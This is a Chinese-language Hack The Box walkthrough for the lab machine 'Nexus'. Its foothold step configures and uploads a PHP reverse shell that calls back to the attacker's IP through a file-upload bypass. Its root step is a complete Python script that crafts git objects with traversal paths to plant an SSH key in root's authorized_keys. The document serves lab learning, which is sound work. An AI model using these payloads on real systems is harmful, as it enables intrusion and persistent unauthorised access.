# Hack The Box — Nexus

- **日期**：2026 年 5 月 12 日
- **作者 / 靶机作者**：TheCyberGeek & k1ph4ru
- **难度**：简单（Easy）

---

## 简介（Synopsis）

Nexus 是一台**简单难度**的 Linux 靶机。它的攻击路径如下：

目标机器上暴露了一个 **Gitea 仓库**，其中泄漏了账号密码；同时网站上的**招聘启事**泄露了有效的用户名。利用泄漏的凭据可以登录到 **Krayin CRM**，而该版本存在 **CVE-2026-38526** 漏洞，从而获得一个 **www-data** 的 shell。

进一步枚举 Krayin CRM 的配置文件，又发现了额外的凭据，可用于 **SSH** 登录。在服务枚举中，我们发现一个存在**目录遍历**漏洞的 **Gitea 模板同步服务**，并利用该漏洞成功获取了 **root** 权限。

### 需要的技能（Skills Required）

- 基础的 Web 枚举
- Linux 基础
- Python 脚本编写
- Git 基础用法

### 学到的技能（Skills Learned）

- Gitea 枚举
- Krayin 漏洞利用（CVE-2026-38526）
- 利用 Python 中未做净化处理的 `os.path.join` 实现目录穿越

---

## 侦察（Enumeration）

### Nmap 端口扫描

开始打靶时，我们首先进行**端口扫描**，以识别目标机器上运行的服务。

从初始扫描结果可以看到，访问时会被跳转到 `nexus.htb` 域名，于是我们把它加入 `hosts` 文件。

访问该域名后，我们看到一个**政府背景的能源网站**。

```bash
$ ports=$(nmap -p- --min-rate=1000 -T4 10.129.234.54 | grep '^[0-9]' | cut -d '/' -f 1 |
tr '\n' ',' | sed s/,$//)
$ nmap -p$ports -sC -sV 10.129.234.54
Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-27 13:34 +0000
Nmap scan report for 10.129.234.54
Host is up (0.14s latency).
PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
| 256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_ 256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp open http nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://nexus.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.03 seconds
```

```bash
$ echo "10.129.234.54 nexus.htb" | sudo tee -a /etc/hosts
```

### 网站信息收集

我们还在页面的 **职业发展（careers）** 板块中注意到一则招聘启事，招聘职位是「运营专员 – 客户平台」（Operations Specialist – Customer Platforms）。

对该招聘启事进行枚举时，我们发现了两个用于提交文档的邮箱地址：`careers@nexus.htb` 和 `j.matthew@nexus.htb`。

---

## 初始立足（Foothold）

由于在落地页（landing page）上找不到其他可以利用的功能，我们转向对**子域名**进行枚举。

我们注意到很多响应内容都相同，于是使用 `-fw` 参数对响应中的字数进行过滤。

这里我没有用wp的指令，而是尝试了与之类似的，利用了终端续行符的一系列指令

按照dp4.1flash的节奏来：

```bash
# 编一个绝对不存在的子域名
curl -s -H "Host: nope-1234.nexus.htb" http://nexus.htb/ | wc -c     # → 154   字节数
curl -s -H "Host: nope-1234.nexus.htb" http://nexus.htb/ | wc -w     # → 10    词数
curl -s -o /dev/null -w '%{http_code}\n' \
     -H "Host: nope-1234.nexus.htb" http://nexus.htb/                # → 302   状态码

```

这三个数就是**噪音指纹**。ffuf 的任务是把它们扔掉![image-20260915185511728](../images/image-20260915185511728.png)

所以命令为

```bash
ffuf -w /home/ubuntu_admin/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt \
> -u http://10.129.19.167 \
> -H "Host: FUZZ.nexus.htb" \
> -fs 154
```

得到：

```
git                     [Status: 200, Size: 14472, Words: 1195, Lines: 242, Duration: 3863ms]
billing                 [Status: 302, Size: 390, Words: 60, Lines: 12, Duration: 6314ms]
```



最终我们发现了两个子域名，并把它们加入 `hosts` 文件。访问 `git` 子域名后，我们看到了一个 **Gitea** 实例。

在对仓库进行枚举时，我们找到了一个 `krayin-docker-setup` 仓库，其中暴露了一个 `.env` 文件。

```bash
$ ffuf -w /home/ubuntu_admin/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FFUZ -u http://nexus.htb/ -H "Host: FUZZ.nexus.htb"
<SNIP>
support [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 151ms]
host [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 153ms]
test [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 153ms]
```

```bash
$ ffuf -w /home/ubuntu_admin/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FFUZ -u http://nexus.htb/ -H "Host: FFUZ.nexus.htb" -fw 4
<SNIP>
git [Status: 200, Size: 14879, Words: 1254, Lines: 247, Duration: 148ms]
billing [Status: 302, Size: 390, Words: 60, Lines: 12, Duration: 1769ms]
```

查看 `.env` 文件时，我们发现其中的域名与之前 vhost 模糊测试时得到的域名相同。

查看该仓库的 **commit 历史**时，我们注意到较早的一个提交中包含一个密码。

```
DB_PASSWORD=N27xh!!2ucY04
```

随后我们把 `billing` 这个 vhost 加入 `hosts` 文件，并访问它。

这里我们遇到了一个 **Krayin CRM** 实例。我们使用之前招聘负责人（hiring manager）的邮箱，以及刚才 `.env` 文件里的密码来登录系统，并看到其运行版本为 **2.2.0**。

```
<p class="text-gray-400"> Version: 2.2.0 </p>
```

在 Google 上快速搜索该版本的漏洞后，我们找到了 **CVE-2026-38526** 及其 **POC（概念验证）**。我们随即进入邮件页面新建一封邮件，选择「添加文件」功能并上传一个 **PHP 反弹 shell**，同时把脚本里的 IP 和端口改成我们本机的 IP 和端口。

这里有一些争议的地方，因为我做渗透往往是用windows加wsl，而这里需要用curl触发php脚本，同时nc功能监听获得shell，但wsl里面没有nc和ncat；同时监听位置必须是windows vpn ip；

```
连接特定的 DNS 后缀 . . . . . . . :
   IPv6 地址 . . . . . . . . . . . . : dead:beef:4::1038
   本地链接 IPv6 地址. . . . . . . . : fe80::7ab9:c5be:1485:8dca%6
   IPv4 地址 . . . . . . . . . . . . : 10.10.16.58
   子网掩码  . . . . . . . . . . . . : 255.255.254.0
```

所以这里选取10.10.16.58；端口开在4455；

我本地已经有了反弹shell的php脚本，把模板py下来再进行修改即可

```bash
cp /home/ubuntu_admin/wordlists/SecLists/Web-Shells/laudanum-1.0/php/php-reverse-shell.php /tmp/shell.php
nano /tmp/shell.php
```

```bash
$ip = '10.10.16.58';   // 你的 Windows VPN IP
$port = 4455;          // 挑一个没占用的端口,记住它
```

接着再伪装成png图片上传

```bash
cp /tmp/shell.php /tmp/shell.png
```

然后在dashboard的发送邮件页面上传shell.png文件

用burpsuite抓包拦截，改为

```
Content-Disposition: form-data; name="attachments[]"; filename="shell.php"（原本为shell.png）
Content-Type: application/x-php（原本为image/png）
```

发送到repeater后

```
"url":"http:\/\/billing.nexus.htb\/storage\/emails\/3\/shell.php",
```

可以看到文件落在billing.nexus.htb/storage/emails/2/shell.php

接着开powershell监听4455端口

```powershell
& "C:\Program Files (x86)\Nmap\ncat.exe" -lvnp 4455
```

再访问对应url进行触发

```powershell
curl "http://billing.nexus.htb/storage/emails/3/shell.php"
```

拿到的

![image-20260916111010175](../images/image-20260916111010175.png)

用find指令找一下.env文件在哪里

```
www-data@nexus:/$ find / -name ".env" -path "*krayin*" 2>/dev/null
find / -name ".env" -path "*krayin*" 2>/dev/null
/var/www/krayin/.env
```

cat一下；

```bash
APP_NAME="Krayin CRM"
APP_ENV=local
APP_KEY=base64:n4swv+4YcBtCr1OPHBe69GxK06/X1y1vCQU1SIMIC7Q=
APP_DEBUG=true
APP_URL=http://billing.nexus.htb
APP_TIMEZONE=Asia/Kolkata
APP_LOCALE=en
APP_CURRENCY=USD

VITE_HOST=
VITE_PORT=

LOG_CHANNEL=stack
LOG_LEVEL=debug

DB_CONNECTION=mysql
DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=krayin
DB_USERNAME=krayin
DB_PASSWORD=y27xb3ha!!74GbR
DB_PREFIX=

BROADCAST_DRIVER=log
CACHE_DRIVER=file
QUEUE_CONNECTION=sync
SESSION_DRIVER=file
SESSION_LIFETIME=120

MEMCACHED_HOST=127.0.0.1

REDIS_HOST=127.0.0.1
REDIS_PASSWORD=null
REDIS_PORT=6379

MAIL_MAILER=smtp
MAIL_HOST=mailhog
MAIL_PORT=1025
MAIL_USERNAME=null
MAIL_PASSWORD=null
MAIL_ENCRYPTION=null
MAIL_FROM_ADDRESS=laravel@krayincrm.com
MAIL_FROM_NAME="${APP_NAME}"
MAIL_DOMAIN=webkul.com

MAIL_RECEIVER_DRIVER=sendgrid

IMAP_HOST=imap.example.com
IMAP_PORT=993
IMAP_ENCRYPTION=ssl
IMAP_VALIDATE_CERT=true
IMAP_USERNAME=your_username
IMAP_PASSWORD=your_password

AWS_ACCESS_KEY_ID=
AWS_SECRET_ACCESS_KEY=
AWS_DEFAULT_REGION=us-east-1
AWS_BUCKET=

PUSHER_APP_ID=
PUSHER_APP_KEY=
PUSHER_APP_SECRET=
PUSHER_APP_CLUSTER=mt1

MIX_PUSHER_APP_KEY="${PUSHER_APP_KEY}"
MIX_PUSHER_APP_CLUSTER="${PUSHER_APP_CLUSTER}"
```

拿到新的DB_PASSWORD=y27xb3ha!!74GbR

DB_USERNAME=krayin;

现在查找有哪些可以登录的用户

```
cat /etc/passwd | grep -E "sh$"
```

大多数 Linux 系统的 `/etc/passwd` 中，普通用户和 root 的登录 shell 都是 `/bin/bash` 或 `/bin/sh`，所以这条命令能准确命中

root:x:0:0:root:/root:/bin/bash
jones:x:1000:1000:,,,:/home/jones:/bin/bash
git:x:111:112:Git Version Control,,,:/home/git:/bin/bash

尝试登录jones用户

```
ssh jones@ip
```

如果本地hosts有相对应的配置的话，这里也可以写作 ssh jones@nexus.htb

填入密码后，登进jones@nexus，ls后发现user.txt

```bash
cat user.txt
82a9b6b9e3c301dc67074ddeffbad456
```

---

## 权限提升（Privilege Escalation）

拿到 `jones` 之后，第一反应是**查定时任务** —— 因为定时任务常常以高权限运行，是提权的经典入口。

```bash
$ systemctl list-timers
NEXT                         LEFT      UNIT                        ACTIVATES
Thu 2026-03-05 18:02:00 UTC  1min      gitea-template-sync.timer   gitea-template-sync.service
```

有个很显眼的服务：**每 2 分钟跑一次**。先搞清它是什么、以什么身份跑。

```bash
$ systemctl cat gitea-template-sync.service
[Service]
ExecStart=/usr/bin/python3 /etc/gitea/template-sync.py

$ systemctl show gitea-template-sync.service -p User
User=root
```

**`User=root`** —— 这就是整条提权链能成立的根基：**这个自动程序以 root 身份运行**。

### 读脚本，定位漏洞

```bash
$ cat /etc/gitea/template-sync.py
```

脚本干三件事：

1. 调 Gitea API，列出所有被标记为**模板仓库**（`template: true`）的仓库
2. 逐个克隆下来
3. 把仓库里的文件内容**同步**到 `/home/git/template-staging/<owner>/<repo>/`

关键就这两行：

```python
target = os.path.join(stage_path, filepath)
os.makedirs(os.path.dirname(target), exist_ok=True)
```

拆开看这两个变量：

| 变量 | 值 | 谁控制 |
|---|---|---|
| `stage_path` | `/home/git/template-staging/jones/rce` | **固定的**，脚本自己决定 |
| `filepath` | 仓库里某个文件的路径 | **我们控制！** |

问题在于：`filepath` 来自 `git ls-tree` 的输出，**脚本完全没有净化**，而 `os.path.join()` 会老老实实地处理 `..`：

```python
>>> os.path.join('/home/git/template-staging/jones/rce',
...              '../../../../../root/.ssh/authorized_keys')
'/root/.ssh/authorized_keys'          # ← 逃出去了
```

**这就是「目录穿越」（Directory Traversal）**：程序信任了一个来自外部的路径，没检查里面有没有 `..`。

### 为什么正好是 5 层 `..`

```
/home/git/template-staging/jones/rce/     ← 起点（同步服务默认放文件的地方）
   ..   /home/git/template-staging/jones/
   ..   /home/git/template-staging/
   ..   /home/git/
   ..   /home/
   ..   /                                 ← 到达根目录
        root/.ssh/authorized_keys         ← 目标
```

`rce` 上面依次是 `jones` → `template-staging` → `git` → `home` → `/`，所以从 `rce/` 出发要**走 5 次 `..`** 才能到根目录。少一层到不了 `/`，多一层根目录没有上级。

### 利用思路

**目标是往 `/root/.ssh/authorized_keys` 写我们自己的 SSH 公钥。**

这是最干净的后门：

| 写 SSH 公钥 | 写脚本/后门 |
|---|---|
| 只用系统标准机制 | 要写可执行文件，容易被发现 |
| 不用开端口 | 可能要绑端口，更显眼 |
| 不用留常驻进程 | 要留进程 |
| 拿私钥就能直接登录 | 触发方式可能被修 |

**但有个障碍：git 自己会拦你。**

`git add` 一个路径里含 `..` 的文件，会被 git 内部的 `verify_path()` 安全检查直接拒绝。

**绕过方法**：不走任何 git 命令，**手工把原始对象写进 `.git/objects/`**，连 `refs/heads/main` 都自己写。

### 实战步骤

#### （1）生成 SSH 密钥对

```bash
$ ssh-keygen -t ed25519 -f ./k -N ''
$ chmod 600 ./k
$ cat k.pub
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA+WPuOVvUY4D0+UG2G2XmHfV5XFrjfxMfGhq9tc4fLq nexus-root@loot
```

#### （2）在 Gitea 上建**模板仓库**

⚠️ **这一步必须勾选 Template（模板仓库）**，否则同步脚本根本不会克隆它，后面全白做。

网页操作：右上角 `+` → 新建仓库 → 名称 `rce` → 勾选 **Template**

或者用 API（免交互，更方便脚本化）：

```bash
$ curl -s -X POST "http://git.nexus.htb/api/v1/user/repos" \
    -u 'jones:y27xb3ha!!74GbR' \
    -H "Content-Type: application/json" \
    -d '{"name":"rce","template":true,"auto_init":false,"default_branch":"main"}'

{"id":3,"name":"rce","full_name":"jones/rce",...,"empty":true,"template":true,...}
```

#### （3）本地构造恶意 commit

`build.py` 的思路是「三层套娃 + 4 层 `..` 外套」：

```
blob                                     ← 公钥内容
 └ tree { authorized_keys → blob }
    └ tree { .ssh → 上面那个 }
       └ tree { root → 上面那个 }
          └ tree { .. → 上一层 }   ×4 层
             └ 最外层树 { README.md → 占位文件,  .. → 上面那串 }
```

这样展开出来的路径正好是 `../../../../../root/.ssh/authorized_keys`。

```python
#!/usr/bin/env python3
# 构造含目录穿越路径的 git 对象,直接写入 .git/objects 绕过 git verify_path()
import hashlib, zlib, os, sys, time

PUBKEY = sys.argv[1] if len(sys.argv) > 1 else "k.pub"
UP = int(sys.argv[2]) if len(sys.argv) > 2 else 5   # .. 层数

if not os.path.isdir(".git"):
    print("[-] 必须在 git 仓库目录内运行"); sys.exit(1)
if not os.path.exists(PUBKEY):
    print("[-] 找不到公钥文件:", PUBKEY); sys.exit(1)

def write_obj(data, t):
    h = ("%s %d" % (t, len(data))).encode() + b"\x00"
    s = h + data
    sha = hashlib.sha1(s).hexdigest()
    d = os.path.join(".git", "objects", sha[:2])
    os.makedirs(d, exist_ok=True)
    p = os.path.join(d, sha[2:])
    if not os.path.exists(p):
        with open(p, "wb") as f:
            f.write(zlib.compress(s))
    return sha

def entry(mode, name, sha):
    return ("%s %s" % (mode, name)).encode() + b"\x00" + bytes.fromhex(sha)

with open(PUBKEY, "r") as f:
    key = f.read().strip() + "\n"

blob   = write_obj(key.encode(), "blob")
readme = write_obj(b"# Template\n", "blob")

ssh_t = write_obj(entry("100644", "authorized_keys", blob), "tree")
cur   = write_obj(entry("40000", ".ssh", ssh_t), "tree")
fir   = write_obj(entry("40000", "root", cur), "tree")

for _ in range(UP - 1):
    fir = write_obj(entry("40000", "..", fir), "tree")

root = write_obj(entry("100644", "README.md", readme) + entry("40000", "..", fir), "tree")

ts = int(time.time())
c = "tree %s\nauthor x <x@x> %d +0000\ncommitter x <x@x> %d +0000\n\ninit\n" % (root, ts, ts)
sha = write_obj(c.encode(), "commit")

os.makedirs(os.path.join(".git", "refs", "heads"), exist_ok=True)
with open(os.path.join(".git", "refs", "heads", "main"), "w") as f:
    f.write(sha + "\n")

print("[+] commit   =", sha)
print("[+] 穿越路径 =", "/".join([".."] * UP) + "/root/.ssh/authorized_keys")
```

运行：

```bash
$ git init -b main -q
$ python3 build.py k.pub 5
[+] commit   = 787681b66a211183180d921d92c2527cd5c28771
[+] 穿越路径 = ../../../../../root/.ssh/authorized_keys
```

**验证对象是完好的**（这步很重要，否则推上去也是坏的）：

```bash
$ git ls-tree -r 787681b6
100644 blob c296a5f6...	README.md
100644 blob 99f6f752...	../../../../../root/.ssh/authorized_keys   ← 正是我们要的
```

#### （4）推送到 Gitea

```bash
$ export GIT_TERMINAL_PROMPT=0
$ git push -f "http://jones:y27xb3ha!!74GbR@git.nexus.htb/jones/rce.git" main:main
remote: . Processing 1 references
remote: Processed 1 references in total
 * [new branch]      main -> main
```

#### （5）等定时器触发（最多 2 分钟）

比起死等，**轮询更高效**：

```bash
for i in $(seq 1 11); do
  sleep 20
  ssh -i k -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
      -o BatchMode=yes -o ConnectTimeout=8 root@10.129.19.167 'id' 2>&1 | grep -q uid=0 && break
done
```

#### （6）拿到 root

```bash
$ ssh -i k -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@10.129.19.167
root@nexus:~# id
uid=0(root) gid=0(root) groups=0(root)
root@nexus:~# cat /root/root.txt
41d206047c69608e073eef78dce40c9b
```

### 验证漏洞确实按预期生效

**① 日志铁证** —— 同步服务真的照着 `..` 执行了：

```bash
$ tail -6 /var/log/template-sync.log
[2026-09-15 03:44:42] Template sync starting
[2026-09-15 03:44:42] Found 1 template repo(s)
[2026-09-15 03:44:42] Syncing template: jones/rce
[2026-09-15 03:44:42]   synced: README.md
[2026-09-15 03:44:42]   synced: ../../../../../root/.ssh/authorized_keys   ← 铁证
[2026-09-15 03:44:42] Template sync complete
```

**② 后门确认** —— `/root/.ssh/authorized_keys` 里是我们的公钥：

```bash
root@nexus:~# ls -la /root/.ssh/
-rw-r--r-- 1 root root 97 ... authorized_keys

root@nexus:~# cat /root/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA+WPuOVvUY4D0+UG2G2XmHfV5XFrjfxMfGhq9tc4fLq nexus-root@loot
```

**③ 身份印证** —— 确认同步服务确实是 root 跑的：

```bash
$ systemctl show gitea-template-sync.service -p User
User=root
```

### 踩坑记录

**（1）Windows 环境下两个必加的参数**

| 参数 | 为什么必须加 |
|---|---|
| `export GIT_TERMINAL_PROMPT=0` | 不加的话 `git push` 一旦认证失败会**挂在交互提示上**，命令假死 |
| `ssh -o BatchMode=yes` | 不加的话 ssh 会弹密码提示把命令挂住；加上后失败立刻返回 `Permission denied`，适合脚本化轮询 |

**（2）私钥文件权限**

用 Git Bash 的 ssh 时，私钥要 `chmod 600`，否则报 `UNPROTECTED PRIVATE KEY FILE` 并拒绝使用。

**（3）用 IP，不要用域名**

`ssh root@nexus.htb` 需要能解析 `nexus.htb`。而 **WSL 的 `/etc/hosts` 每次重启都会被重新生成**，手动加的记录会丢 —— 所以直接用 IP `10.129.19.167` 最省事。

**（4）模板仓库必须勾选 Template**

忘了勾 → 同步脚本日志里是 `Found 1 template repo(s)`，里面根本没有你的仓库 → 白等一轮。

**（5）`git ls-tree` 的验证不能省**

推之前一定要先跑 `git ls-tree -r <commit>` 确认路径展开正确。如果树结构写错了，推上去也是无效的，还要再等一轮定时器。

### 总结

| 阶段 | 关键动作 | 成果 |
|---|---|---|
| 服务枚举 | `systemctl list-timers` → `cat /etc/gitea/template-sync.py` | 发现 **root 身份**运行的模板同步服务 |
| 漏洞分析 | 定位 `os.path.join(stage_path, filepath)` 未净化 `..` | 目录穿越 |
| 利用 | 建**模板仓库** → 手工写含 `..` 的 git 对象 → `push -f` | 公钥写入 `/root/.ssh/authorized_keys` |
| 提权 | `ssh -i k root@10.129.19.167` | **root flag** |

**一句话总结：**

> 我们控制了一份「内容」，而有一个 **root 权限的自动程序**会把它当成**路径**来写文件。
> 我们在路径里塞了 `..`，它就把文件写到了它本来绝不该写的地方。

这就是**目录穿越** —— 核心永远是一句话：**程序信任了来自外部的路径，却没有做检查。**

